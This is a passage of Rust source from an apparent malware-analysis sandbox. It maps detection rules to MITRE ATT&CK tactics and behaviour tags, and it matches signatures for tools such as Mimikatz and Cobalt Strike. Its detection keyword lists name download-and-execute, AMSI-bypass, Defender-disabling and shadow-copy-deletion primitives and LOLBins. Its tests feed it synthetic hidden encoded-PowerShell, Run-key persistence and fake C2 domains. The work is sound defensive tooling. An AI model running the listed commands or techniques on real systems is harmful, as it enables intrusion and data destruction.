                caps.insert("Crypto & Impact / Ransomware".to_string());
            }
            "KDX-STAT-009" => {
                caps.insert("Known Malware Family Signature".to_string());
            }
            "KDX-DYN-037" => {
                caps.insert("Kernel Driver / BYOVD".to_string());
            }
            "KDX-DYN-038" => {
                caps.insert("UAC Bypass & Privilege Escalation".to_string());
            }
            "KDX-DYN-039" => {
                caps.insert("Input / Clipboard Capture".to_string());
            }
            "KDX-DYN-046" => {
                caps.insert("Screen / Audio Capture".to_string());
            }
            "KDX-STAT-012" => {
                caps.insert("Binary Masquerading & Impersonation".to_string());
            }
            "KDX-STAT-013" => {
                caps.insert("Shortcut / Initial Access Payload".to_string());
            }
            "KDX-DYN-061" => {
                caps.insert("DLL Side-Loading & Module Load".to_string());
            }
            "KDX-DYN-062" | "KDX-DYN-063" => {
                caps.insert("Multi-Stage Execution Chain".to_string());
            }
            "KDX-DYN-064" | "KDX-DYN-068" => {
                caps.insert("Defense Evasion & Anti-Analysis".to_string());
            }
            "KDX-DYN-066" => {
                caps.insert("PowerShell ETW ScriptBlock Execution".to_string());
            }
            "KDX-DYN-067" => {
                caps.insert("Inter-Process Communication (Named Pipe)".to_string());
            }
            "KDX-DYN-069" => {
                caps.insert("Crypto & Impact / Ransomware".to_string());
            }
            "KDX-NET-009" => {
                caps.insert("Network Scanning & Discovery".to_string());
            }
            "KDX-NET-010" => {
                caps.insert("Exfiltration & Tunneling".to_string());
            }
            _ => {}
        }
        let code = f.mitre_technique.split_whitespace().next().unwrap_or("");
        if code.starts_with("T1547")
            || code.starts_with("T1546")
            || code.starts_with("T1543")
            || code.starts_with("T1053")
        {
            caps.insert("System Persistence".to_string());
        } else if code.starts_with("T1071")
            || code.starts_with("T1048")
            || code.starts_with("T1568")
            || code.starts_with("T1572")
            || code.starts_with("T1090")
            || code.starts_with("T1197")
        {
            caps.insert("C2 & Network Communication".to_string());
        } else if code.starts_with("T1003") || code.starts_with("T1555") {
            caps.insert("Credential Harvesting".to_string());
        } else if code.starts_with("T1033") || code.starts_with("T1087") {
            caps.insert("Host & Domain Discovery".to_string());
        } else if code.starts_with("T1218")
            || code.starts_with("T1127")
            || code.starts_with("T1202")
            || code.starts_with("T1204")
        {
            caps.insert("Signed Binary Proxy Execution (LOLBin)".to_string());
        } else if code.starts_with("T1560") {
            caps.insert("Data Staging & Collection".to_string());
        } else if code.starts_with("T1574") {
            caps.insert("Defense Evasion & Anti-Analysis".to_string());
        } else if code.starts_with("T1486") {
            caps.insert("Crypto & Impact / Ransomware".to_string());
        }
    }
    caps.into_iter().collect()
}

/// Map a MITRE ATT&CK technique identifier (e.g. `T1059.001 (PowerShell)`) to a canonical Kill-Chain tactic.
pub fn classify_mitre_tactic(technique: &str) -> &'static str {
    let code = technique.split_whitespace().next().unwrap_or(technique);
    if code.starts_with("T1059")
        || code.starts_with("T1106")
        || code.starts_with("T1047")
        || code.starts_with("T1218")
        || code.starts_with("T1127")
        || code.starts_with("T1204")
    {
        "Execution"
    } else if code.starts_with("T1547")
        || code.starts_with("T1546")
        || code.starts_with("T1543")
        || code.starts_with("T1053")
    {
        "Persistence"
    } else if code.starts_with("T1548") || code.starts_with("T1068") {
        "Privilege Escalation"
    } else if code.starts_with("T1027")
        || code.starts_with("T1562")
        || code.starts_with("T1070")
        || code.starts_with("T1564")
        || code.starts_with("T1497")
        || code.starts_with("T1055")
        || code.starts_with("T1553")
        || code.starts_with("T1036")
        || code.starts_with("T1202")
        || code.starts_with("T1574")
    {
        "Defense Evasion"
    } else if code.starts_with("T1003") || code.starts_with("T1555") {
        "Credential Access"
    } else if code.starts_with("T1033") || code.starts_with("T1087") {
        "Discovery"
    } else if code.starts_with("T1021") {
        "Lateral Movement"
    } else if code.starts_with("T1115")
        || code.starts_with("T1056")
        || code.starts_with("T1113")
        || code.starts_with("T1123")
        || code.starts_with("T1560")
    {
        "Collection"
    } else if code.starts_with("T1071")
        || code.starts_with("T1105")
        || code.starts_with("T1197")
        || code.starts_with("T1568")
        || code.starts_with("T1572")
        || code.starts_with("T1090")
    {
        "Command and Control"
    } else if code.starts_with("T1048") {
        "Exfiltration"
    } else if code.starts_with("T1490")
        || code.starts_with("T1565")
        || code.starts_with("T1489")
        || code.starts_with("T1486")
    {
        "Impact"
    } else {
        "Other"
    }
}

/// Pure-Rust high-confidence signature scanner (`KDX-STAT-009`) excluding PDB debug files to avoid false positives.
fn scan_static_signatures(sample_bytes: &[u8]) -> Option<BehavioralFinding> {
    if sample_bytes.len() < 32 || sample_bytes.starts_with(b"Microsoft C/C++ MSF") {
        return None;
    }
    let slice = &sample_bytes[..sample_bytes.len().min(4 * 1024 * 1024)];
    let mut hits = Vec::new();

    if bytes_contain_ascii_ci(slice, b"\\pipe\\msagent_")
        || bytes_contain_ascii_ci(slice, b"\\pipe\\msse-")
        || (bytes_contain_ascii_ci(slice, b"reflectiveloader")
            && bytes_contain_ascii_ci(slice, b"beacon.dll"))
    {
        hits.push("Signature: CobaltStrike.Beacon.PipeOrReflectiveLoader".to_string());
    }
    if (bytes_contain_ascii_ci(slice, b"gentilkiwi")
        && (bytes_contain_ascii_ci(slice, b"sekurlsa::")
            || bytes_contain_ascii_ci(slice, b"lsadump::")))
        || (bytes_contain_ascii_ci(slice, b"mimikatz")
            && bytes_contain_ascii_ci(slice, b"sekurlsa::"))
    {
        hits.push("Signature: HackTool.Win32.Mimikatz".to_string());
    }
    if bytes_contain_ascii_ci(slice, b"metsrv.dll") && bytes_contain_ascii_ci(slice, b"stdapi_") {
        hits.push("Signature: Backdoor.Metasploit.Meterpreter".to_string());
    }
    if bytes_contain_ascii_ci(slice, b"all your files have been encrypted")
        && (bytes_contain_ascii_ci(slice, b".onion") || bytes_contain_ascii_ci(slice, b"bitcoin"))
    {
        hits.push("Signature: Ransom.Generic.RansomNotePattern".to_string());
    }

    if hits.is_empty() {
        None
    } else {
        Some(BehavioralFinding {
            rule_id: "KDX-STAT-009".to_string(),
            title: "Yüksek Güvenilirlikli Tehdit İmzası (Statik İmza Motoru)".to_string(),
            mitre_technique: "T1027 (Obfuscated Files or Information)".to_string(),
            severity: Severity::Critical,
            evidence: hits,
        })
    }
}

fn analyze_non_pe_script(
    sample_bytes: &[u8],
    findings: &mut Vec<BehavioralFinding>,
    decoded_commands: &mut Vec<DecodedPayload>,
) {
    if !(16..=2_097_152).contains(&sample_bytes.len())
        || sample_bytes.starts_with(b"Microsoft C/C++ MSF")
    {
        return;
    }
    let printable = sample_bytes
        .iter()
        .filter(|&&b| (0x20..=0x7e).contains(&b) || matches!(b, b'\r' | b'\n' | b'\t'))
        .count();
    if printable * 100 < sample_bytes.len() * 85 {
        return;
    }
    let Ok(text) = std::str::from_utf8(sample_bytes) else {
        return;
    };
    let lower = text.to_ascii_lowercase();
    const SCRIPT_PRIMITIVES: &[&str] = &[
        "invoke-expression",
        "frombase64string",
        "downloadstring",
        "downloadfile",
        "net.webclient",
        "wscript.shell",
        "-encodedcommand",
        "set-mppreference",
        "disablerealtimemonitoring",
        "vssadmin delete shadows",
        "activexobject",
        "msxml2.xmlhttp",
        "shell.application",
        "io.compression",
        "gzipstream",
        "deflatestream",
        "marshal]::copy",
        "amsiutils",
        "amsiinitfailed",
        "-bxor",
    ];
    let mut hits: Vec<String> = SCRIPT_PRIMITIVES
        .iter()
        .filter(|kw| lower.contains(**kw))
        .map(|kw| (*kw).to_string())
        .collect();
    if lower
        .split_whitespace()
        .any(|tok| matches!(tok, "iex" | "-enc" | "-ec"))
    {
        hits.push("iex/-enc".to_string());
    }
    if hits.len() < 2 {
        return;
    }

    findings.push(BehavioralFinding {
        rule_id: "KDX-STAT-008".to_string(),
        title: "Şüpheli Betik / Script İndirici (PS/VBS/HTA/Batch)".to_string(),
        mitre_technique: "T1059 (Command and Scripting Interpreter)".to_string(),
        severity: Severity::High,
        evidence: hits,
    });

    let ind = extract_static_indicators(text.as_bytes());
    let external_urls: Vec<String> = ind
        .urls
        .into_iter()
        .filter(|u| !is_benign_toolchain_url(u))
        .collect();
    if !external_urls.is_empty() && !findings.iter().any(|f| f.rule_id == "KDX-STAT-004") {
        findings.push(BehavioralFinding {
            rule_id: "KDX-STAT-004".to_string(),
            title: "Betik İçinde Gömülü Harici C2 / İndirme URL'leri".to_string(),
            mitre_technique: "T1071 (Application Layer Protocol)".to_string(),
            severity: Severity::Low,
            evidence: external_urls,
        });
    }

    inspect_command_text_payloads(
        text,
        "script-static-encoded-command",
        findings,
        decoded_commands,
    );
}

fn inspect_command_text_payloads(
    text: &str,
    encoded_source: &str,
    findings: &mut Vec<BehavioralFinding>,
    decoded_commands: &mut Vec<DecodedPayload>,
) {
    let deobf = deobfuscate_command_line(text);
    if let Some(clean) = &deobf
        && !decoded_commands.iter().any(|d| d.decoded_text == *clean)
    {
        decoded_commands.push(DecodedPayload {
            source: "command-deobfuscation".to_string(),
            encoded_preview: text.chars().take(64).collect(),
            decoded_text: clean.clone(),
        });
    }

    for candidate in std::iter::once(text).chain(deobf.as_deref()) {
        for lit in decode_obfuscated_literals(candidate) {
            if !decoded_commands
                .iter()
                .any(|d| d.decoded_text == lit.decoded_text)
            {
                decoded_commands.push(lit);
            }
        }
        let tokens: Vec<&str> = candidate.split_whitespace().collect();
        for pair in tokens.windows(2) {
            let flag = pair[0].to_ascii_lowercase();
            if matches!(
                flag.as_str(),
                "-encodedcommand" | "/encodedcommand" | "-enc" | "-ec"
            ) {
                let payload = pair[1].trim_matches(|c: char| matches!(c, '"' | '\'' | ';' | ')'));
                if payload.len() >= 8
                    && let Some(raw) = decode_base64(payload)
                    && let Some(decoded_text) = decode_utf16le_or_utf8_text(&raw)
                    && !decoded_commands
                        .iter()
                        .any(|d| d.decoded_text == decoded_text)
                {
                    decoded_commands.push(DecodedPayload {
                        source: encoded_source.to_string(),
                        encoded_preview: payload.chars().take(48).collect(),
                        decoded_text,
                    });
                }
            }
        }
        let urls: Vec<String> = extract_static_indicators(candidate.as_bytes())
            .urls
            .into_iter()
            .filter(|u| !is_benign_toolchain_url(u))
            .collect();
        if !urls.is_empty() && !findings.iter().any(|f| f.rule_id == "KDX-STAT-004") {
            findings.push(BehavioralFinding {
                rule_id: "KDX-STAT-004".to_string(),
                title: "Komut / Betik İçinde Gömülü Harici URL'ler".to_string(),
                mitre_technique: "T1071 (Application Layer Protocol)".to_string(),
                severity: Severity::Low,
                evidence: urls,
            });
        }
    }
}

fn analyze_lnk_metadata(
    lnk: &LnkMetadata,
    findings: &mut Vec<BehavioralFinding>,
    decoded_commands: &mut Vec<DecodedPayload>,
) {
    let raw_cmd = lnk.combined_command();
    if raw_cmd.is_empty() {
        return;
    }
    inspect_command_text_payloads(
        &raw_cmd,
        "lnk-static-encoded-command",
        findings,
        decoded_commands,
    );

    let normalized = deobfuscate_command_line(&raw_cmd).unwrap_or_else(|| raw_cmd.clone());
    let lower = normalized.to_ascii_lowercase();
    const LNK_LOLBINS: &[&str] = &[
        "powershell",
        "pwsh",
        "cmd.exe",
        "cmd /c",
        "mshta",
        "wscript",
        "cscript",
        "rundll32",
        "regsvr32",
        "certutil",
        "bitsadmin",
        "forfiles",
        "pcalua",
        "conhost",
        "curl ",
        "iex ",
        "-encodedcommand",
        " -enc ",
        "http://",
        "https://",
    ];
    let mut hits: Vec<String> = LNK_LOLBINS
        .iter()
        .filter(|kw| lower.contains(**kw))
        .map(|kw| kw.trim().to_string())
        .collect();
    if let Some(show) = &lnk.show_command
        && (show.contains("Minimized") || show.contains("Hidden"))
        && lnk.arguments.is_some()
    {
        hits.push(format!("window={show}"));
    }
    if !hits.is_empty() {
        hits.push(format!(
            "command={}",
            normalized.chars().take(180).collect::<String>()
        ));
        findings.push(BehavioralFinding {
            rule_id: "KDX-STAT-013".to_string(),
            title: "Zararlı Kısayol (LNK) Komut / LOLBin Yükü".to_string(),
            mitre_technique: "T1204.002 (Malicious File)".to_string(),
            severity: Severity::High,
            evidence: hits,
        });
    }
}

fn build_kill_chain(findings: &[BehavioralFinding]) -> Vec<KillChainStage> {
    const TACTIC_ORDER: &[&str] = &[
        "Execution",
        "Persistence",
        "Privilege Escalation",
        "Defense Evasion",
        "Credential Access",
        "Discovery",
        "Lateral Movement",
        "Collection",
        "Command and Control",
        "Exfiltration",
        "Impact",
        "Other",
    ];
    let mut grouped: std::collections::HashMap<&'static str, (usize, Severity, BTreeSet<String>)> =
        std::collections::HashMap::new();
    for f in findings {
        let tactic = classify_mitre_tactic(&f.mitre_technique);
        let entry = grouped
            .entry(tactic)
            .or_insert_with(|| (0, f.severity, BTreeSet::new()));
        entry.0 += 1;
        if f.severity > entry.1 {
            entry.1 = f.severity;
        }
        if let Some(code) = f.mitre_technique.split_whitespace().next()
            && !code.is_empty()
        {
            entry.2.insert(code.to_string());
        }
    }
    TACTIC_ORDER
        .iter()
        .filter_map(|&tactic| {
            grouped
                .remove(tactic)
                .map(|(count, max_sev, techs)| KillChainStage {
                    tactic: tactic.to_string(),
                    finding_count: count,
                    max_severity: max_sev,
                    techniques: techs.into_iter().collect(),
                })
        })
        .collect()
}

fn derive_behavioral_tags(
    findings: &[BehavioralFinding],
    decoded_commands: &[DecodedPayload],
    quarantined: &[QuarantinedArtifact],
) -> Vec<String> {
    let mut tags = BTreeSet::new();
    if !decoded_commands.is_empty() {
        tags.insert("obfuscation".to_string());
    }
    if !quarantined.is_empty() {
        tags.insert("dropper".to_string());
    }
    for f in findings {
        let code = f
            .mitre_technique
            .split_whitespace()
            .next()
            .unwrap_or(&f.mitre_technique);
        match f.rule_id.as_str() {
            "KDX-DYN-004" | "KDX-DYN-005" | "KDX-DYN-023" => {
                tags.insert("ransomware".to_string());
            }
            "KDX-DYN-003" | "KDX-DYN-006" | "KDX-DYN-024" => {
                tags.insert("dropper".to_string());
            }
            "KDX-NET-001" | "KDX-STAT-004" => {
                tags.insert("c2-network".to_string());
            }
            "KDX-NET-002" => {
                tags.insert("dga".to_string());
                tags.insert("c2-network".to_string());
            }
            "KDX-NET-003" => {
                tags.insert("beaconing".to_string());
                tags.insert("c2-network".to_string());
            }
            "KDX-NET-004" => {
                tags.insert("exfiltration".to_string());
                tags.insert("c2-network".to_string());
            }
            "KDX-STAT-001" | "KDX-STAT-002" | "KDX-STAT-005" | "KDX-STAT-007" => {
                tags.insert("packed".to_string());
            }
            "KDX-STAT-008" => {
                tags.insert("script-or-dotnet".to_string());
                tags.insert("obfuscation".to_string());
            }
            "KDX-STAT-009" => {
                tags.insert("threat-signature".to_string());
            }
            "KDX-STAT-010" => {
                tags.insert("ransomware".to_string());
                tags.insert("crypto".to_string());
            }
            "KDX-DYN-030" => {
                tags.insert("ransomware".to_string());
            }
            "KDX-DYN-031" | "KDX-DYN-032" | "KDX-DYN-035" | "KDX-DYN-036" => {
                tags.insert("persistence".to_string());
            }
            "KDX-NET-005" => {
                tags.insert("c2-network".to_string());
            }
            "KDX-DYN-033" => {
                tags.insert("evasion".to_string());
            }
            "KDX-DYN-034" => {
                tags.insert("injection-api".to_string());
            }
            "KDX-STAT-006" => {
                tags.insert("evasion".to_string());
            }
            "KDX-STAT-003" | "KDX-STAT-011" => {
                tags.insert("injection-api".to_string());
            }
            "KDX-DYN-037" => {
                tags.insert("byovd-driver".to_string());
            }
            "KDX-DYN-038" => {
                tags.insert("uac-bypass".to_string());
            }
            "KDX-DYN-039" => {
                tags.insert("collection".to_string());
            }
            "KDX-DYN-040" => {
                tags.insert("evasion".to_string());
                tags.insert("c2-network".to_string());
            }
            "KDX-DYN-041" => {
                tags.insert("credential-access".to_string());
            }
            "KDX-DYN-042" => {
                tags.insert("c2-network".to_string());
                tags.insert("tunneling".to_string());
            }
            "KDX-DYN-043" => {
                tags.insert("lolbin".to_string());
            }
            "KDX-STAT-012" => {
                tags.insert("masquerading".to_string());
            }
            "KDX-STAT-013" => {
                tags.insert("lnk-launcher".to_string());
                tags.insert("lolbin".to_string());
            }
            "KDX-NET-006" | "KDX-NET-007" => {
                tags.insert("tunneling".to_string());
                tags.insert("c2-network".to_string());
            }
            "KDX-DYN-054" => {
                tags.insert("persistence".to_string());
                tags.insert("wmi".to_string());
            }
            "KDX-DYN-055" => {
                tags.insert("bits-transfer".to_string());
                tags.insert("lolbin".to_string());
            }
            "KDX-DYN-056" => {
                tags.insert("credential-access".to_string());
            }
            "KDX-DYN-057" => {
                tags.insert("collection".to_string());
            }
            "KDX-DYN-058" | "KDX-DYN-059" => {
                tags.insert("persistence".to_string());
            }
            "KDX-DYN-060" => {
                tags.insert("evasion".to_string());
                tags.insert("amsi".to_string());
            }
            "KDX-DYN-061" => {
                tags.insert("dll-sideloading".to_string());
            }
            "KDX-DYN-062" => {
                tags.insert("dropper".to_string());
                tags.insert("drop-and-execute".to_string());
            }
            "KDX-DYN-063" => {
                tags.insert("spawn-chain".to_string());
                tags.insert("lolbin".to_string());
            }
            "KDX-DYN-064" => {
                tags.insert("evasion".to_string());
            }
            "KDX-DYN-065" => {
                tags.insert("ransomware".to_string());
            }
            "KDX-NET-008" | "KDX-NET-010" => {
                tags.insert("c2-network".to_string());
                tags.insert("exfiltration".to_string());
            }
            "KDX-DYN-066" => {
                tags.insert("powershell".to_string());
                tags.insert("etw-scriptblock".to_string());
            }
            "KDX-DYN-067" => {
                tags.insert("named-pipe".to_string());
                tags.insert("c2-ipc".to_string());
            }
            "KDX-DYN-068" => {
                tags.insert("evasion".to_string());
            }
            "KDX-DYN-069" => {
                tags.insert("ransomware".to_string());
                tags.insert("recovery-inhibit".to_string());
            }
            "KDX-NET-009" => {
                tags.insert("port-sweep".to_string());
                tags.insert("discovery".to_string());
            }
            "KDX-DYN-044" | "KDX-DYN-048" => {
                tags.insert("persistence".to_string());
            }
            "KDX-DYN-045" => {
                tags.insert("credential-access".to_string());
            }
            "KDX-DYN-046" => {
                tags.insert("collection".to_string());
            }
            "KDX-DYN-047" => {
                tags.insert("evasion".to_string());
            }
            _ => {}
        }
        if code.starts_with("T1490") || code.starts_with("T1486") {
            tags.insert("ransomware".to_string());
        } else if code.starts_with("T1574") {
            tags.insert("dll-sideloading".to_string());
        } else if code.starts_with("T1105") {
            tags.insert("dropper".to_string());
        } else if code.starts_with("T1071") {
            tags.insert("c2-network".to_string());
        } else if code.starts_with("T1572") || code.starts_with("T1090") {
            tags.insert("c2-network".to_string());
            tags.insert("tunneling".to_string());
        } else if code.starts_with("T1036") {
            tags.insert("masquerading".to_string());
        } else if code.starts_with("T1113")
            || code.starts_with("T1123")
            || code.starts_with("T1560")
        {
            tags.insert("collection".to_string());
        } else if code.starts_with("T1048") {
            tags.insert("exfiltration".to_string());
        } else if code.starts_with("T1568") {
            tags.insert("dga".to_string());
        } else if code.starts_with("T1547")
            || code.starts_with("T1546")
            || code.starts_with("T1543")
            || code.starts_with("T1053")
        {
            tags.insert("persistence".to_string());
        } else if code.starts_with("T1059") || code.starts_with("T1027") {
            tags.insert("obfuscation".to_string());
        } else if code.starts_with("T1562")
            || code.starts_with("T1070")
            || code.starts_with("T1564")
            || code.starts_with("T1497")
        {
            tags.insert("evasion".to_string());
        } else if code.starts_with("T1003") || code.starts_with("T1555") {
            tags.insert("credential-access".to_string());
        } else if code.starts_with("T1033") {
            tags.insert("discovery".to_string());
        } else if code.starts_with("T1021") {
            tags.insert("lateral-movement".to_string());
        } else if code.starts_with("T1218")
            || code.starts_with("T1047")
            || code.starts_with("T1197")
            || code.starts_with("T1127")
            || code.starts_with("T1202")
        {
            tags.insert("lolbin".to_string());
        } else if code.starts_with("T1106") {
            tags.insert("injection-api".to_string());
        }
    }
    tags.into_iter().collect()
}

fn is_likely_dga_domain(domain: &str) -> bool {
    let left = domain.trim().split('.').next().unwrap_or("");
    if left.len() < 14 || left.chars().any(char::is_whitespace) {
        return false;
    }
    let lower = left.to_ascii_lowercase();
    if shannon_entropy(lower.as_bytes()) < 3.6 {
        return false;
    }
    let has_digit = lower.bytes().any(|b| b.is_ascii_digit());
    let distinct_consonants = lower
        .bytes()
        .filter(|b| {
            b.is_ascii_alphabetic() && !matches!(b, b'a' | b'e' | b'i' | b'o' | b'u' | b'y')
        })
        .collect::<BTreeSet<_>>()
        .len();
    has_digit || distinct_consonants >= 5
}

#[cfg(test)]
mod tests {
    use super::*;
    use kinedex_protocol::TelemetrySource;

    #[test]
    fn behavioral_rules_flag_powershell_and_persistence() {
        let events = vec![
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand AAAA",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::RegistryWrite,
                r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Evil = C:\Temp\a.exe",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::FileWrite,
                r"C:\Users\Public\Temp\drop.dll",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::DnsQuery,
                "c2.bad.example",
                TelemetrySource::HostNetworkSink,
            ),
        ];

        let report = analyze_telemetry("case-1", &"a".repeat(64), b"MZ-test", &events);
        assert!(report.risk_score >= 80);
        assert_eq!(report.findings.len(), 4);
        assert_eq!(report.iocs.domains, vec!["c2.bad.example".to_string()]);
        let html = render_html_report(&report, &events);
        assert!(html.contains("T1059.001"));
    }

    #[test]
    fn extracts_ascii_utf16_urls_and_suspicious_apis() {
        let mut blob =
            b"VirtualAllocEx\0WriteProcessMemory\0https://c2.example.invalid/stage\0".to_vec();
        for ch in "CreateRemoteThread\0".encode_utf16() {
            blob.extend_from_slice(&ch.to_le_bytes());
        }
        let ind = extract_static_indicators(&blob);
        assert!(ind.suspicious_apis.contains(&"VirtualAllocEx".to_string()));
        assert!(
            ind.suspicious_apis
                .contains(&"WriteProcessMemory".to_string())
        );
        assert!(
            ind.suspicious_apis
                .contains(&"CreateRemoteThread".to_string())
        );
        assert!(ind.urls.iter().any(|u| u.contains("c2.example.invalid")));
    }

    #[test]
    fn finds_indicators_past_2000_preceding_strings_and_skips_crt_false_positives() {
        let mut blob = Vec::new();
        for i in 0..2200u32 {
            blob.extend_from_slice(format!("noise_str_{i:05}\0").as_bytes());
        }
        blob.extend_from_slice(b"VirtualAllocEx\0https://late.example.test/beacon\0");

        let ind = extract_static_indicators(&blob);
        assert!(ind.suspicious_apis.contains(&"VirtualAllocEx".to_string()));
        assert!(ind.urls.iter().any(|u| u.contains("late.example.test")));

        let mut pe = vec![0u8; 512];
        pe[0] = b'M';
        pe[1] = b'Z';
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x94..0x96].copy_from_slice(&0xf0u16.to_le_bytes());
        pe[0x98..0x9a].copy_from_slice(&0x020bu16.to_le_bytes());
        pe.extend_from_slice(
            b"LoadLibraryW\0GetProcAddress\0IsDebuggerPresent\0VirtualAlloc\0CreateProcessW\0https://github.com/rust-lang/rust\0",
        );

        let report = analyze_telemetry("clean-crt", &"0".repeat(64), &pe, &[]);
        assert!(
            !report
                .findings
                .iter()
                .any(|f| f.rule_id == "KDX-STAT-003" || f.rule_id == "KDX-STAT-004"),
            "CRT APIs and toolchain URLs should not trigger KDX-STAT-003/004: {:?}",
            report.findings
        );
    }

    #[test]
    fn iat_cross_check_triggers_kdx_stat_003() {
        let mut pe = vec![0u8; 0x900];
        pe[0..2].copy_from_slice(b"MZ");
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
        pe[0x94..0x96].copy_from_slice(&0xf0u16.to_le_bytes());
        pe[0x98..0x9a].copy_from_slice(&0x020bu16.to_le_bytes());
        pe[0x98 + 60..0x98 + 64].copy_from_slice(&0x400u32.to_le_bytes());
        pe[0x98 + 108..0x98 + 112].copy_from_slice(&16u32.to_le_bytes());
        pe[0x98 + 112 + 8..0x98 + 112 + 12].copy_from_slice(&0x2000u32.to_le_bytes());

        let sec_off = 0x98 + 0xf0;
        pe[sec_off..sec_off + 6].copy_from_slice(b".rdata");
        pe[sec_off + 8..sec_off + 12].copy_from_slice(&0x500u32.to_le_bytes());
        pe[sec_off + 12..sec_off + 16].copy_from_slice(&0x2000u32.to_le_bytes());
        pe[sec_off + 16..sec_off + 20].copy_from_slice(&0x500u32.to_le_bytes());
        pe[sec_off + 20..sec_off + 24].copy_from_slice(&0x400u32.to_le_bytes());

        pe[0x400..0x404].copy_from_slice(&0x2030u32.to_le_bytes());
        pe[0x40c..0x410].copy_from_slice(&0x2050u32.to_le_bytes());
        pe[0x410..0x414].copy_from_slice(&0x2030u32.to_le_bytes());
        pe[0x430..0x438].copy_from_slice(&0x2060u64.to_le_bytes());
        pe[0x438..0x440].copy_from_slice(&0x2080u64.to_le_bytes());
        pe[0x450..0x45d].copy_from_slice(b"KERNEL32.DLL\0");
        pe[0x462..0x471].copy_from_slice(b"VirtualAllocEx\0");
        pe[0x482..0x495].copy_from_slice(b"WriteProcessMemory\0");

        let report = analyze_telemetry("case-iat", &"b".repeat(64), &pe, &[]);
        assert!(
            report.findings.iter().any(|f| f.rule_id == "KDX-STAT-003"),
            "expected KDX-STAT-003 from IAT imports"
        );
        assert!(
            report
                .static_pe
                .as_ref()
                .and_then(|p| p.import_hash.as_ref())
                .is_some()
        );
        let html = render_html_report(&report, &[]);
        assert!(html.contains("Import Hash"));
    }

    #[test]
    fn parses_pe64_exports_authenticode_and_high_entropy_overlay() {
        let mut pe = vec![0u8; 0x800];
        pe[0..2].copy_from_slice(b"MZ");
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
        pe[0x94..0x96].copy_from_slice(&0xf0u16.to_le_bytes());
        pe[0x96..0x98].copy_from_slice(&0x2000u16.to_le_bytes()); // DLL flag
        pe[0x98..0x9a].copy_from_slice(&0x020bu16.to_le_bytes());
        pe[0x98 + 60..0x98 + 64].copy_from_slice(&0x400u32.to_le_bytes());
        pe[0x98 + 108..0x98 + 112].copy_from_slice(&16u32.to_le_bytes());
        // Export Directory [0] RVA = 0x2000, Size = 0x40
        pe[0x98 + 112..0x98 + 116].copy_from_slice(&0x2000u32.to_le_bytes());
        pe[0x98 + 116..0x98 + 120].copy_from_slice(&0x40u32.to_le_bytes());
        // Security Directory [4] raw offset = 0x700, Size = 64
        pe[0x98 + 112 + 32..0x98 + 112 + 36].copy_from_slice(&0x700u32.to_le_bytes());
        pe[0x98 + 112 + 36..0x98 + 112 + 40].copy_from_slice(&64u32.to_le_bytes());

        let sec_off = 0x98 + 0xf0;
        pe[sec_off..sec_off + 6].copy_from_slice(b".rdata");
        pe[sec_off + 8..sec_off + 12].copy_from_slice(&0x400u32.to_le_bytes());
        pe[sec_off + 12..sec_off + 16].copy_from_slice(&0x2000u32.to_le_bytes());
        pe[sec_off + 16..sec_off + 20].copy_from_slice(&0x400u32.to_le_bytes());
        pe[sec_off + 20..sec_off + 24].copy_from_slice(&0x400u32.to_le_bytes());

        // Export Directory at 0x400 (RVA 0x2000)
        pe[0x400 + 12..0x400 + 16].copy_from_slice(&0x2030u32.to_le_bytes()); // Name RVA
        pe[0x400 + 24..0x400 + 28].copy_from_slice(&2u32.to_le_bytes()); // NumberOfNames
        pe[0x400 + 32..0x400 + 36].copy_from_slice(&0x2040u32.to_le_bytes()); // AddressOfNames RVA
        pe[0x430..0x439].copy_from_slice(b"evil.dll\0");
        pe[0x440..0x444].copy_from_slice(&0x2050u32.to_le_bytes());
        pe[0x444..0x448].copy_from_slice(&0x2070u32.to_le_bytes());
        pe[0x450..0x461].copy_from_slice(b"ReflectiveLoader\0");
        pe[0x470..0x482].copy_from_slice(b"DllRegisterServer\0");

        // Append 40 KiB high-entropy pseudo-random overlay beyond end of .rdata (0x800)
        let mut seed = 0x1234_5678_9abc_def0u64;
        for _ in 0..40_960 {
            seed = seed.wrapping_mul(6364136223846793005).wrapping_add(1);
            pe.push((seed >> 24) as u8);
        }

        let report = analyze_telemetry("case-overlay", &"c".repeat(64), &pe, &[]);
        let meta = report.static_pe.as_ref().expect("static_pe");
        assert!(meta.is_dll);
        assert!(meta.has_authenticode);
        assert_eq!(meta.export_dll_name.as_deref(), Some("evil.dll"));
        assert_eq!(
            meta.exports,
            vec![
                "ReflectiveLoader".to_string(),
                "DllRegisterServer".to_string()
            ]
        );
        assert_eq!(meta.overlay_bytes, 40_960);
        assert!(meta.overlay_entropy >= 7.2);
        assert!(report.findings.iter().any(|f| f.rule_id == "KDX-STAT-005"));

        let html = render_html_report(&report, &[]);
        assert!(html.contains("PE Dışa Aktarma Tablosu (EAT)"));
        assert!(html.contains("ReflectiveLoader"));
        assert!(html.contains("İmzalı"));
    }

    #[test]
    fn detects_dga_domain_and_c2_beaconing() {
        let mut events = Vec::new();
        for _ in 0..4 {
            events.push(TelemetryEvent::new_now(
                EventKind::DnsQuery,
                "xk9q4m2p8v1z7r3a.example.invalid",
                TelemetrySource::HostNetworkSink,
            ));
        }
        events.push(TelemetryEvent::new_now(
            EventKind::DnsQuery,
            "updates.example.com",
            TelemetrySource::HostNetworkSink,
        ));

        let report = analyze_telemetry("case-net", &"d".repeat(64), b"plain", &events);
        let ids: Vec<&str> = report.findings.iter().map(|f| f.rule_id.as_str()).collect();
        assert!(
            ids.contains(&"KDX-NET-002"),
            "expected DGA finding: {ids:?}"
        );
